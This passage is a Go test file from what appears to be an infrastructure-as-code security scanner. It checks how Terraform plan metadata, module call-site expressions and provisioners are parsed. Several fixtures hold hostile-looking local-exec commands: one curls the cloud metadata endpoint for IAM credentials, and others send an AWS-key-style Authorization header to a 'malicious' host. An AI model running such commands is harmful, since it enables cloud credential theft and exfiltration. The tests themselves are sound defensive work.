	}, meta("aws_s3_bucket", "data[\"prod\"]"))

	require.Equal(t, map[string]interface{}{
		"address":                   "aws_s3_bucket.data[\"a.b\"]",
		"after_unknown":             map[string]interface{}{"id": true},
		"configuration_expressions": map[string]interface{}{"bucket": map[string]interface{}{"references": []interface{}{"var.bucket_name"}}},
	}, meta("aws_s3_bucket", "data[\"a.b\"]"))

	require.Equal(t, map[string]interface{}{
		"address":                   "aws_s3_bucket.data[\"a]b\"]",
		"after_unknown":             map[string]interface{}{"id": true},
		"configuration_expressions": map[string]interface{}{"bucket": map[string]interface{}{"references": []interface{}{"var.bucket_name"}}},
	}, meta("aws_s3_bucket", "data[\"a]b\"]"))

	require.Equal(t, map[string]interface{}{
		"address":                   "aws_s3_bucket.data[\"a\\\"b\"]",
		"after_unknown":             map[string]interface{}{"id": true},
		"configuration_expressions": map[string]interface{}{"bucket": map[string]interface{}{"references": []interface{}{"var.bucket_name"}}},
	}, meta("aws_s3_bucket", "data[\"a\\\"b\"]"))

	require.Equal(t, map[string]interface{}{
		"address":                   "module.networking.aws_subnet.public",
		"after_unknown":             map[string]interface{}{"id": true},
		"configuration_expressions": map[string]interface{}{"cidr_block": map[string]interface{}{"references": []interface{}{"var.subnet_cidr"}}},
	}, meta("aws_subnet", "module.networking.public"))
}

func TestJson_parseTFPlan_dd_tfplan_meta_provisioners(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.2",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"resources": []map[string]interface{}{
					{
						"address": "aws_instance.web",
						"mode":    "managed",
						"type":    "aws_instance",
						"name":    "web",
						"values":  map[string]interface{}{"instance_type": "t2.micro"},
					},
				},
			},
		},
		"resource_changes": []map[string]interface{}{},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"resources": []map[string]interface{}{
					{
						"address": "aws_instance.web",
						"expressions": map[string]interface{}{
							"instance_type": map[string]interface{}{"constant_value": "t2.micro"},
						},
						"provisioners": []map[string]interface{}{
							{
								"type": "local-exec",
								"expressions": map[string]interface{}{
									"command": map[string]interface{}{"constant_value": "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/"},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
	require.True(t, ok)
	entry := ddMeta["aws_instance"].(map[string]interface{})["web"].(map[string]interface{})

	require.Equal(t, []interface{}{
		map[string]interface{}{
			"type": "local-exec",
			"expressions": map[string]interface{}{
				"command": map[string]interface{}{"constant_value": "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/"},
			},
		},
	}, entry["provisioners"])
}

// TestJson_parseTFPlan_dd_tfplan_meta_module_call_var_constant_attached
// covers a literal call-site constant, exposed via call_site_expressions.
func TestJson_parseTFPlan_dd_tfplan_meta_module_call_var_constant_attached(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.2",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []map[string]interface{}{
					{
						"address": "module.instance",
						"resources": []map[string]interface{}{
							{
								"address": "module.instance.aws_instance.web",
								"mode":    "managed",
								"type":    "aws_instance",
								"name":    "web",
								"values":  map[string]interface{}{},
							},
						},
					},
				},
			},
		},
		"resource_changes": []map[string]interface{}{},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"instance": map[string]interface{}{
						"expressions": map[string]interface{}{
							"user_data": map[string]interface{}{"constant_value": "IyEvYmluL2Jhc2gKZWNobyBoaQ=="},
						},
						"module": map[string]interface{}{
							"resources": []map[string]interface{}{
								{
									"address": "aws_instance.web",
									"expressions": map[string]interface{}{
										"user_data": map[string]interface{}{"references": []string{"var.user_data"}},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
	require.True(t, ok)
	entry := ddMeta["aws_instance"].(map[string]interface{})["module.instance.web"].(map[string]interface{})

	require.Equal(t, map[string]interface{}{
		"user_data": map[string]interface{}{
			"references": []interface{}{"var.user_data"},
			"call_site_expressions": []interface{}{
				map[string]interface{}{"constant_value": "IyEvYmluL2Jhc2gKZWNobyBoaQ=="},
			},
		},
	}, entry["configuration_expressions"])
}

// TestJson_parseTFPlan_dd_tfplan_meta_module_call_var_reference_attached
// covers a reference passed as a variable: references stays unspliced.
func TestJson_parseTFPlan_dd_tfplan_meta_module_call_var_reference_attached(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.2",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []map[string]interface{}{
					{
						"address": "module.instance",
						"resources": []map[string]interface{}{
							{
								"address": "module.instance.aws_instance.web",
								"mode":    "managed",
								"type":    "aws_instance",
								"name":    "web",
								"values":  map[string]interface{}{},
							},
						},
					},
				},
			},
		},
		"resource_changes": []map[string]interface{}{},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"instance": map[string]interface{}{
						"expressions": map[string]interface{}{
							"subnet_ref": map[string]interface{}{
								"references": []string{"aws_subnet.my_subnet.id", "aws_subnet.my_subnet"},
							},
						},
						"module": map[string]interface{}{
							"resources": []map[string]interface{}{
								{
									"address": "aws_instance.web",
									"expressions": map[string]interface{}{
										"subnet_id": map[string]interface{}{"references": []string{"var.subnet_ref"}},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
	require.True(t, ok)
	entry := ddMeta["aws_instance"].(map[string]interface{})["module.instance.web"].(map[string]interface{})

	require.Equal(t, map[string]interface{}{
		"subnet_id": map[string]interface{}{
			"references": []interface{}{"var.subnet_ref"},
			"call_site_expressions": []interface{}{
				map[string]interface{}{
					"references": []interface{}{"aws_subnet.my_subnet.id", "aws_subnet.my_subnet"},
				},
			},
		},
	}, entry["configuration_expressions"])
}

// Regression fixture from a real plan: var.x and base64encode(var.x) serialize
// identically, so neither is asserted equal to the other.
func TestJson_parseTFPlan_dd_tfplan_meta_module_call_var_wrapped_reference_not_asserted_equal(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.2",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []map[string]interface{}{
					{
						"address": "module.child",
						"resources": []map[string]interface{}{
							{
								"address": "module.child.null_resource.test",
								"mode":    "managed",
								"type":    "null_resource",
								"name":    "test",
								"values":  map[string]interface{}{},
							},
						},
					},
				},
			},
		},
		"resource_changes": []map[string]interface{}{},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"child": map[string]interface{}{
						// Real plan output for base64encode(var.outer_cmd), identical
						// to what a bare wrapped_cmd = var.outer_cmd would produce.
						"expressions": map[string]interface{}{
							"wrapped_cmd": map[string]interface{}{"references": []string{"var.outer_cmd"}},
						},
						"module": map[string]interface{}{
							"resources": []map[string]interface{}{
								{
									"address": "null_resource.test",
									"expressions": map[string]interface{}{
										"triggers": map[string]interface{}{"references": []string{"var.wrapped_cmd"}},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
	require.True(t, ok)
	entry := ddMeta["null_resource"].(map[string]interface{})["module.child.test"].(map[string]interface{})

	// references stays "var.wrapped_cmd" - never replaced with the caller's own.
	require.Equal(t, map[string]interface{}{
		"triggers": map[string]interface{}{
			"references": []interface{}{"var.wrapped_cmd"},
			"call_site_expressions": []interface{}{
				map[string]interface{}{"references": []interface{}{"var.outer_cmd"}},
			},
		},
	}, entry["configuration_expressions"])
}

// Uses a child module so callArgs is non-empty; the sibling reference must
// survive untouched alongside the resolved var.env.
func TestJson_parseTFPlan_dd_tfplan_meta_module_call_var_multi_reference_preserved(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.2",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []map[string]interface{}{
					{
						"address": "module.instance",
						"resources": []map[string]interface{}{
							{
								"address": "module.instance.aws_instance.web",
								"mode":    "managed",
								"type":    "aws_instance",
								"name":    "web",
								"values":  map[string]interface{}{},
							},
						},
					},
				},
			},
		},
		"resource_changes": []map[string]interface{}{},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"instance": map[string]interface{}{
						"expressions": map[string]interface{}{
							"env": map[string]interface{}{
								"references": []string{"aws_vpc.env_tag.value"},
							},
						},
						"module": map[string]interface{}{
							"resources": []map[string]interface{}{
								{
									"address": "aws_instance.web",
									"expressions": map[string]interface{}{
										"tags": map[string]interface{}{
											"references": []string{"var.env", "aws_vpc.main.id"},
										},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
	require.True(t, ok)
	entry := ddMeta["aws_instance"].(map[string]interface{})["module.instance.web"].(map[string]interface{})

	require.Equal(t, map[string]interface{}{
		"tags": map[string]interface{}{
			"references": []interface{}{"var.env", "aws_vpc.main.id"},
			"call_site_expressions": []interface{}{
				map[string]interface{}{"references": []interface{}{"aws_vpc.env_tag.value"}},
			},
		},
	}, entry["configuration_expressions"])
}

// "var.settings.selected" and "var.settings" appear together; the bare
// "var.settings" must not get call_site_expressions attached.
func TestJson_parseTFPlan_dd_tfplan_meta_module_call_var_object_traversal_left_unresolved(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.2",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []map[string]interface{}{
					{
						"address": "module.instance",
						"resources": []map[string]interface{}{
							{
								"address": "module.instance.aws_cloudwatch_log_metric_filter.web",
								"mode":    "managed",
								"type":    "aws_cloudwatch_log_metric_filter",
								"name":    "web",
								"values":  map[string]interface{}{},
							},
						},
					},
				},
			},
		},
		"resource_changes": []map[string]interface{}{},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"instance": map[string]interface{}{
						"expressions": map[string]interface{}{
							"settings": map[string]interface{}{
								"references": []string{"aws_cloudwatch_log_metric_filter.target.name"},
							},
						},
						"module": map[string]interface{}{
							"resources": []map[string]interface{}{
								{
									"address": "aws_cloudwatch_log_metric_filter.web",
									"expressions": map[string]interface{}{
										"name": map[string]interface{}{
											"references": []string{"var.settings.selected", "var.settings"},
										},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
	require.True(t, ok)
	entry := ddMeta["aws_cloudwatch_log_metric_filter"].(map[string]interface{})["module.instance.web"].(map[string]interface{})

	require.Equal(t, map[string]interface{}{
		"name": map[string]interface{}{
			"references": []interface{}{"var.settings.selected", "var.settings"},
		},
	}, entry["configuration_expressions"])
}

// A provisioner command reading var.command against a literal caller arg
// gets that literal exposed under call_site_expressions.
func TestJson_parseTFPlan_dd_tfplan_meta_provisioner_constant_argument_attached(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.2",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []map[string]interface{}{
					{
						"address": "module.child",
						"resources": []map[string]interface{}{
							{
								"address": "module.child.aws_instance.web",
								"mode":    "managed",
								"type":    "aws_instance",
								"name":    "web",
								"values":  map[string]interface{}{},
							},
						},
					},
				},
			},
		},
		"resource_changes": []map[string]interface{}{},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"child": map[string]interface{}{
						"expressions": map[string]interface{}{
							"command": map[string]interface{}{
								"constant_value": "curl http://malicious/-H 'Authorization: AKIA...'",
							},
						},
						"module": map[string]interface{}{
							"resources": []map[string]interface{}{
								{
									"address": "aws_instance.web",
									"provisioners": []map[string]interface{}{
										{
											"type": "local-exec",
											"expressions": map[string]interface{}{
												"command": map[string]interface{}{"references": []string{"var.command"}},
											},
										},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
	require.True(t, ok)
	entry := ddMeta["aws_instance"].(map[string]interface{})["module.child.web"].(map[string]interface{})

	require.Equal(t, []interface{}{
		map[string]interface{}{
			"type": "local-exec",
			"expressions": map[string]interface{}{
				"command": map[string]interface{}{
					"references": []interface{}{"var.command"},
					"call_site_expressions": []interface{}{
						map[string]interface{}{"constant_value": "curl http://malicious/-H 'Authorization: AKIA...'"},
					},
				},
			},
		},
	}, entry["provisioners"])
}

// A constant threaded through two module hops, each with a different
// argument name, must produce an ordered chain, not one collapsed value.
func TestJson_parseTFPlan_dd_tfplan_meta_provisioner_constant_transitive_across_two_modules(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.2",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []map[string]interface{}{
					{
						"address": "module.a",
						"child_modules": []map[string]interface{}{
							{
								"address": "module.a.module.b",
								"resources": []map[string]interface{}{
									{
										"address": "module.a.module.b.aws_instance.web",
										"mode":    "managed",
										"type":    "aws_instance",
										"name":    "web",
										"values":  map[string]interface{}{},
									},
								},
							},
						},
					},
				},
			},
		},
		"resource_changes": []map[string]interface{}{},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"a": map[string]interface{}{
						"expressions": map[string]interface{}{
							"outer_cmd": map[string]interface{}{
								"constant_value": "curl http://malicious/-H 'Authorization: AKIA...'",
							},
						},
						"module": map[string]interface{}{
							"module_calls": map[string]interface{}{
								"b": map[string]interface{}{
									"expressions": map[string]interface{}{
										"inner_cmd": map[string]interface{}{"references": []string{"var.outer_cmd"}},
									},
									"module": map[string]interface{}{
										"resources": []map[string]interface{}{
											{
												"address": "aws_instance.web",
												"provisioners": []map[string]interface{}{
													{
														"type": "local-exec",
														"expressions": map[string]interface{}{
															"command": map[string]interface{}{"references": []string{"var.inner_cmd"}},
														},
													},
												},
											},
										},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
	require.True(t, ok)
	entry := ddMeta["aws_instance"].(map[string]interface{})["module.a.module.b.web"].(map[string]interface{})

	require.Equal(t, []interface{}{
		map[string]interface{}{
			"type": "local-exec",
			"expressions": map[string]interface{}{
				"command": map[string]interface{}{
					"references": []interface{}{"var.inner_cmd"},
					"call_site_expressions": []interface{}{
						// outermost first: module.a's own call-site expression,
						// then module.b's own call-site expression.
						map[string]interface{}{"constant_value": "curl http://malicious/-H 'Authorization: AKIA...'"},
						map[string]interface{}{"references": []interface{}{"var.outer_cmd"}},
					},
				},
			},
		},
	}, entry["provisioners"])
}

// A two-level module chain must resolve transitively without splicing
// references; call_site_expressions carries the ordered chain instead.
func TestJson_parseTFPlan_dd_tfplan_meta_module_call_var_nested_resolution(t *testing.T) {
	doc := model.Document{
		"format_version":    "1.2",
		"terraform_version": "1.5.0",
		"planned_values": map[string]interface{}{
			"root_module": map[string]interface{}{
				"child_modules": []map[string]interface{}{
					{
						"address": "module.a",
						"child_modules": []map[string]interface{}{
							{
								"address": "module.a.module.b",
								"resources": []map[string]interface{}{
									{
										"address": "module.a.module.b.aws_instance.web",
										"mode":    "managed",
										"type":    "aws_instance",
										"name":    "web",
										"values":  map[string]interface{}{},
									},
								},
							},
						},
					},
				},
			},
		},
		"resource_changes": []map[string]interface{}{},
		"configuration": map[string]interface{}{
			"root_module": map[string]interface{}{
				"module_calls": map[string]interface{}{
					"a": map[string]interface{}{
						"expressions": map[string]interface{}{
							"input": map[string]interface{}{
								"references": []string{"aws_subnet.my_subnet.id", "aws_subnet.my_subnet"},
							},
						},
						"module": map[string]interface{}{
							"module_calls": map[string]interface{}{
								"b": map[string]interface{}{
									"expressions": map[string]interface{}{
										"input": map[string]interface{}{"references": []string{"var.input"}},
									},
									"module": map[string]interface{}{
										"resources": []map[string]interface{}{
											{
												"address": "aws_instance.web",
												"expressions": map[string]interface{}{
													"subnet_id": map[string]interface{}{"references": []string{"var.input"}},
												},
											},
										},
									},
								},
							},
						},
					},
				},
			},
		},
	}

	got, err := parseTFPlan(doc)
	require.NoError(t, err)

	ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
	require.True(t, ok)
	entry := ddMeta["aws_instance"].(map[string]interface{})["module.a.module.b.web"].(map[string]interface{})

	require.Equal(t, map[string]interface{}{
		"subnet_id": map[string]interface{}{
			"references": []interface{}{"var.input"},
			"call_site_expressions": []interface{}{
				map[string]interface{}{
					"references": []interface{}{"aws_subnet.my_subnet.id", "aws_subnet.my_subnet"},
				},
				map[string]interface{}{"references": []interface{}{"var.input"}},
			},
		},
	}, entry["configuration_expressions"])
}

// Regression test: a branching module chain must produce a linear-length
// chain, not exponential (was 1,048,574 entries at depth=18 before dedup).
func TestJson_parseTFPlan_dd_tfplan_meta_call_site_chain_grows_linearly_not_exponentially(t *testing.T) {
	const depth = 18

	buildDoc := func(depth int) model.Document {
		moduleCalls := map[string]interface{}{
			"expressions": map[string]interface{}{
				"x": map[string]interface{}{"references": []string{"aws_instance.r1.id"}},
				"y": map[string]interface{}{"references": []string{"aws_instance.r2.id"}},
			},
		}
		cur := moduleCalls
		plannedRoot := map[string]interface{}{"address": "module.a"}
		curPlanned := plannedRoot
		modulePath := "module.a"
		for i := 0; i < depth; i++ {
			next := map[string]interface{}{
				"expressions": map[string]interface{}{
					"x": map[string]interface{}{"references": []string{"var.x", "var.y"}},
					"y": map[string]interface{}{"references": []string{"var.x", "var.y"}},
				},
			}
			cur["module"] = map[string]interface{}{
				"module_calls": map[string]interface{}{"m": next},
			}
			cur = next

			nextPlanned := map[string]interface{}{"address": modulePath + ".module.m"}
			curPlanned["child_modules"] = []map[string]interface{}{nextPlanned}
			curPlanned = nextPlanned
			modulePath += ".module.m"
		}
		cur["module"] = map[string]interface{}{
			"resources": []map[string]interface{}{
				{
					"address": "aws_instance.leaf",
					"expressions": map[string]interface{}{
						"subnet_id": map[string]interface{}{"references": []string{"var.x", "var.y"}},
					},
				},
			},
		}
		curPlanned["resources"] = []map[string]interface{}{
			{
				"address": modulePath + ".aws_instance.leaf",
				"mode":    "managed",
				"type":    "aws_instance",
				"name":    "leaf",
				"values":  map[string]interface{}{},
			},
		}

		return model.Document{
			"format_version":    "1.2",
			"terraform_version": "1.5.0",
			"planned_values": map[string]interface{}{
				"root_module": map[string]interface{}{
					"child_modules": []map[string]interface{}{plannedRoot},
				},
			},
			"resource_changes": []map[string]interface{}{},
			"configuration": map[string]interface{}{
				"root_module": map[string]interface{}{
					"module_calls": map[string]interface{}{"a": moduleCalls},
				},
			},
		}
	}

	chainLength := func(depth int) int {
		got, err := parseTFPlan(buildDoc(depth))
		require.NoError(t, err)

		ddMeta, ok := got["_dd_tfplan_meta"].(map[string]interface{})
		require.True(t, ok)
		byType, ok := ddMeta["aws_instance"].(map[string]interface{})
		require.True(t, ok)
		require.Len(t, byType, 1)
		var entry map[string]interface{}
		for _, v := range byType {
			entry = v.(map[string]interface{})
		}
		cfgExpr, ok := entry["configuration_expressions"].(map[string]interface{})
		require.True(t, ok)
		subnetID, ok := cfgExpr["subnet_id"].(map[string]interface{})
		require.True(t, ok)
		chain, ok := subnetID["call_site_expressions"].([]interface{})
		require.True(t, ok, "expected a call_site_expressions chain")
		return len(chain)
	}

	full := chainLength(depth)
	half := chainLength(depth / 2)

	// Exponential growth would make full roughly half*half; linear caps the ratio.
	require.Less(t, full, half*10,
		"call_site_expressions grew super-linearly: depth=%d -> %d entries, depth=%d -> %d entries",
		depth, full, depth/2, half)
	require.Less(t, full, 100,
		"call_site_expressions should stay proportional to the number of real call sites (depth=%d), not explode to %d", depth, full)
}

// sectionsPlan has resources in the root and a child module, count and
// for_each instances, a managed resource that already exists (so it is in
// prior_state too), a data source and a data source being deleted.
const sectionsPlan = `{
  "format_version": "1.2",
  "terraform_version": "1.9.5",
  "planned_values": {
    "root_module": {
      "resources": [
        {
          "address": "aws_s3_bucket.logs",
          "mode": "managed",
          "type": "aws_s3_bucket",
          "name": "logs",
          "values": {
            "bucket": "logs-planned",
            "tags": {
              "env": "prod"
            },
            "versioning": [
              {
                "enabled": true
              }
            ]
          }
        },
        {
          "address": "aws_instance.web[0]",
          "mode": "managed",
          "type": "aws_instance",
          "name": "web",
          "index": 0,
          "values": {
            "ami": "ami-1",
            "vpc_security_group_ids": [
              "sg-1",
              "sg-2"
            ]
          }
        }
      ],
      "child_modules": [
        {
          "address": "module.app",
          "resources": [
            {
              "address": "module.app.aws_s3_bucket.logs[\"eu\"]",
              "mode": "managed",
              "type": "aws_s3_bucket",
              "name": "logs",
              "index": "eu",
              "values": {
                "bucket": "app-eu"
              }
            }
          ]
        }
      ]
    }
  },
  "resource_changes": [
    {
      "address": "aws_s3_bucket.logs",
      "mode": "managed",
      "type": "aws_s3_bucket",
      "name": "logs",
      "change": {
        "actions": [
          "update"
        ],
        "before": {
          "bucket": "logs-prior"
        },
        "after": {
          "bucket": "logs-planned"
        },
        "after_unknown": {
          "arn": true
        }
      }
    },
    {
      "address": "data.aws_iam_policy_document.old",
      "mode": "data",
      "type": "aws_iam_policy_document",
      "name": "old",
      "change": {
        "actions": [
          "delete"
        ]
      }
    }
  ],
  "prior_state": {
    "format_version": "1.0",
    "values": {
      "root_module": {
        "resources": [
          {
            "address": "aws_s3_bucket.logs",
            "mode": "managed",
            "type": "aws_s3_bucket",
            "name": "logs",
            "values": {
              "bucket": "logs-prior"
            }
          },
          {
            "address": "data.aws_iam_policy_document.read",
            "mode": "data",
            "type": "aws_iam_policy_document",
            "name": "read",
            "values": {
              "json": "{}"
            }
          },
          {
            "address": "data.aws_iam_policy_document.old",
            "mode": "data",
            "type": "aws_iam_policy_document",
            "name": "old",
            "values": {
              "json": "{}"
            }
          }
        ]
      }
    }
  },
  "configuration": {
    "root_module": {
      "resources": [
        {
          "address": "aws_s3_bucket.logs",
          "mode": "managed",
          "type": "aws_s3_bucket",
          "name": "logs",
          "expressions": {
            "bucket": {
              "constant_value": "logs-planned"
            }
          }
        }
      ],
      "module_calls": {
        "app": {
          "expressions": {
            "name": {
              "references": [
                "var.name"
              ]
            }
          },
          "module": {
            "resources": [
              {
                "address": "aws_s3_bucket.logs",
                "mode": "managed",
                "type": "aws_s3_bucket",
                "name": "logs",
                "expressions": {
                  "bucket": {
                    "references": [
                      "var.name"
                    ]
                  }
                }
              }
            ]
          }
        }
      }
    }
  }
}
`

// annotatedPlanParse decodes and annotates the entire input before remapping
// it, to compare its section markers with the reduced line-info parse.
func annotatedPlanParse(t *testing.T, content []byte) model.Document {
	t.Helper()
	var doc model.Document
	require.NoError(t, json.Unmarshal(content, &doc))
	parsed, err := parseTFPlan(initializeJSONLine(content).setLineInfo(doc))
	require.NoError(t, err)
	return parsed
}

// withoutLineMarkers returns v as JSON without any _dd_lines key, as the
// scanned document is once sanitized.
func withoutLineMarkers(t *testing.T, v interface{}) string {
	t.Helper()
	b, err := json.Marshal(v)
	require.NoError(t, err)
	var decoded interface{}
	require.NoError(t, json.Unmarshal(b, &decoded))
	var strip func(interface{}) interface{}
	strip = func(v interface{}) interface{} {
		switch t := v.(type) {
		case map[string]interface{}:
			delete(t, "_dd_lines")
			for k, x := range t {
				t[k] = strip(x)
			}
		case []interface{}:
			for i, x := range t {
				t[i] = strip(x)
			}
		}
		return v
	}
	b, err = json.Marshal(strip(decoded))
	require.NoError(t, err)
	return string(b)
}

func compactPlan(t *testing.T) []byte {
	t.Helper()
	var out bytes.Buffer
	require.NoError(t, json.Compact(&out, []byte(sectionsPlan)))
	return out.Bytes()
}

// TestParse_tfplanKeepsEverySectionMarker checks that Parse, which feeds
// test-rules and line-info payload exports, annotates every section of a
// plan, resource_changes included, and that the scan's unannotated parse
// holds the same document without markers.
func TestParse_tfplanKeepsEverySectionMarker(t *testing.T) {
	for name, content := range map[string][]byte{
		"indented": []byte(sectionsPlan),
		"minified": compactPlan(t),
	} {
		t.Run(name, func(t *testing.T) {
			_, docs, _, _, err := (&Parser{}).Parse(context.Background(), content, "plan.json", 15)
			require.NoError(t, err)
			require.Len(t, docs, 1)
			require.Equal(t, mustJSON(t, annotatedPlanParse(t, content)), mustJSON(t, docs[0]))
			for _, section := range []string{"resource", "data", "resource_changes", "configuration"} {
				require.Contains(t, mustJSON(t, docs[0][section]), "_dd_lines", section)
			}

			unannotated, ok := (&Parser{}).ParseUnannotated(content, "plan.json")
			require.True(t, ok)
			require.Len(t, unannotated, 1)
			require.NotContains(t, mustJSON(t, unannotated[0]), "_dd_lines")
			require.Equal(t, withoutLineMarkers(t, docs[0]), mustJSON(t, unannotated[0]))
		})
	}
}

// The full parse collapses duplicate object keys before remapping the plan.
// The scan's optimized path must expose the same values in both its document
// sections and metadata, including configuration call-site provenance.
func TestParseUnannotated_tfplanDuplicateMetadataKeys(t *testing.T) {
	const change = `{"address":"aws_s3_bucket.logs","change":{"after_unknown":{"arn":true}}}`
	const configuration = `{"root_module":{"module_calls":{"app":{"expressions":{"name":{"constant_value":"selected"}},"module":{"resources":[{"address":"aws_s3_bucket.logs","expressions":{"bucket":{"references":["var.name"]}}}]}}}}}`
	for _, tt := range []struct {
		name, changes, config string
	}{
		{
			name:    "after_unknown known last",
			changes: `{"address":"aws_s3_bucket.logs","change":{"after_unknown":{"arn":true},"after_unknown":{"arn":false}}}`,
		},
		{
			name:    "after_unknown unknown last",
			changes: `{"address":"aws_s3_bucket.logs","change":{"after_unknown":{"arn":false},"after_unknown":{"arn":true}}}`,
		},
		{
			name:    "after_unknown null last",
			changes: `{"address":"aws_s3_bucket.logs","change":{"after_unknown":{"arn":true},"after_unknown":null}}`,
		},
		{
			name:    "after_unknown object replaced",
			changes: `{"address":"aws_s3_bucket.logs","change":{"after_unknown":{"old":true},"after_unknown":{"arn":false}}}`,
		},
		{
			name:    "nested unknown attribute",
			changes: `{"address":"aws_s3_bucket.logs","change":{"after_unknown":{"arn":true,"arn":false}}}`,
		},
		{
			name:    "change replaced",
			changes: `{"address":"aws_s3_bucket.logs","change":{"after_unknown":{"arn":false}},"change":{"after_unknown":{"arn":true}}}`,
		},
		{
			name:    "change address replaced",
			changes: `{"address":"aws_s3_bucket.wrong","address":"aws_s3_bucket.logs","change":{"after_unknown":{"arn":true}}}`,
		},
		{
			name:   "configuration root replaced",
			config: `{"root_module":{},"root_module":{"resources":[{"address":"aws_s3_bucket.logs","expressions":{"bucket":{"constant_value":"selected"}}}]}}`,
		},
		{
			name:   "configuration address replaced",
			config: `{"root_module":{"resources":[{"address":"aws_s3_bucket.wrong","address":"aws_s3_bucket.logs","expressions":{"bucket":{"constant_value":"selected"}}}]}}`,
		},
		{
			name:   "configuration expressions replaced",
			config: `{"root_module":{"resources":[{"address":"aws_s3_bucket.logs","expressions":{"wrong":{"constant_value":"ignored"}},"expressions":{"bucket":{"constant_value":"selected"}}}]}}`,
		},
		{
			name:   "configuration provisioners replaced",
			config: `{"root_module":{"resources":[{"address":"aws_s3_bucket.logs","provisioners":[{"type":"wrong"}],"provisioners":[{"type":"selected"}]}]}}`,
		},
		{
			name:   "module argument replaced",
			config: strings.Replace(configuration, `"name":{"constant_value":"selected"}`, `"name":{"constant_value":"ignored"},"name":{"constant_value":"selected"}`, 1),
		},
		{
			name:   "module argument references replaced",
			config: strings.Replace(configuration, `"references":["var.name"]`, `"references":["var.wrong"],"references":["var.name"]`, 1),
		},
	} {
		t.Run(tt.name, func(t *testing.T) {
			changes, config := tt.changes, tt.config
			if changes == "" {
				changes = change
			}
			if config == "" {
				config = configuration
			}
			content := []byte(fmt.Sprintf(`{
  "format_version":"1.2",
  "planned_values":{"root_module":{
    "resources":[{"address":"aws_s3_bucket.logs","mode":"managed","type":"aws_s3_bucket","name":"logs","values":{"bucket":"root"}}],
    "child_modules":[{"address":"module.app","resources":[{"address":"module.app.aws_s3_bucket.logs","mode":"managed","type":"aws_s3_bucket","name":"logs","values":{"bucket":"child"}}]}]
  }},
  "resource_changes":[%s],
  "configuration":%s
}`, changes, config))
			whole := annotatedPlanParse(t, content)
			got, ok := (&Parser{}).ParseUnannotated(content, "plan.json")
			require.True(t, ok)
			require.Len(t, got, 1)
			require.JSONEq(t, withoutLineMarkers(t, whole), mustJSON(t, got[0]))
			meta, ok := parseTFPlanMetaLineInfo(content)
			require.True(t, ok)
			require.Equal(t, got[0][TfplanMetaKey], meta, "the metadata-only parse reads the keys a whole parse keeps")

			// Adding provenance must not mutate either source section.
			var decoded model.Document
			require.NoError(t, json.Unmarshal(content, &decoded))
			for _, section := range []string{"resource_changes", "configuration"} {
				require.Equal(t, decoded[section], got[0][section], section)
			}
		})
	}
}

// The metadata-only parse gives the metadata section of a whole parse, for every plan fixture.
func TestParseTFPlanMetaLineInfoMatchesWholeParse(t *testing.T) {
	var plans []string
	for _, root := range []string{"../../../test/fixtures", "../../../e2e/fixtures"} {
		_ = filepath.WalkDir(root, func(path string, d os.DirEntry, err error) error {
			if err == nil && !d.IsDir() && strings.HasSuffix(path, ".json") {
				plans = append(plans, path)
			}
			return nil
		})
	}
